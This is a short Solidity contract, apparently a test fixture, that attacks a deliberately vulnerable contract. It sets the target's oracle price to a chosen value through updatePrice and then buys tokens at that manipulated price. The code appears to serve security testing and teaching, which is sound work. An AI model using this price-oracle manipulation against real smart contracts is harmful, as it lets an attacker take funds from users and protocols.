// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/OracleManipulationVulnerable.sol";

contract OracleManipulationAttack {
    OracleManipulationVulnerable public target;

    constructor(address _target) {
        target = OracleManipulationVulnerable(_target);
    }

    // Main attack function used by the test
    function attack() external payable {
        require(msg.value > 0, "Send ETH");

        // Manipulate the oracle price.
        target.updatePrice(100);

        // Buy tokens using the manipulated price.
        target.buyTokens{value: msg.value}();
    }

    // Direct price manipulation
    function manipulatePrice(uint256 _fakePrice) external {
        target.updatePrice(_fakePrice);
    }

    function getPrice() external view returns (uint256) {
        return target.tokenPrice();
    }

    // Buy tokens using the manipulated price
    function buyTokens() external payable returns (uint256) {
        return target.buyTokens{value: msg.value}();
    }
}
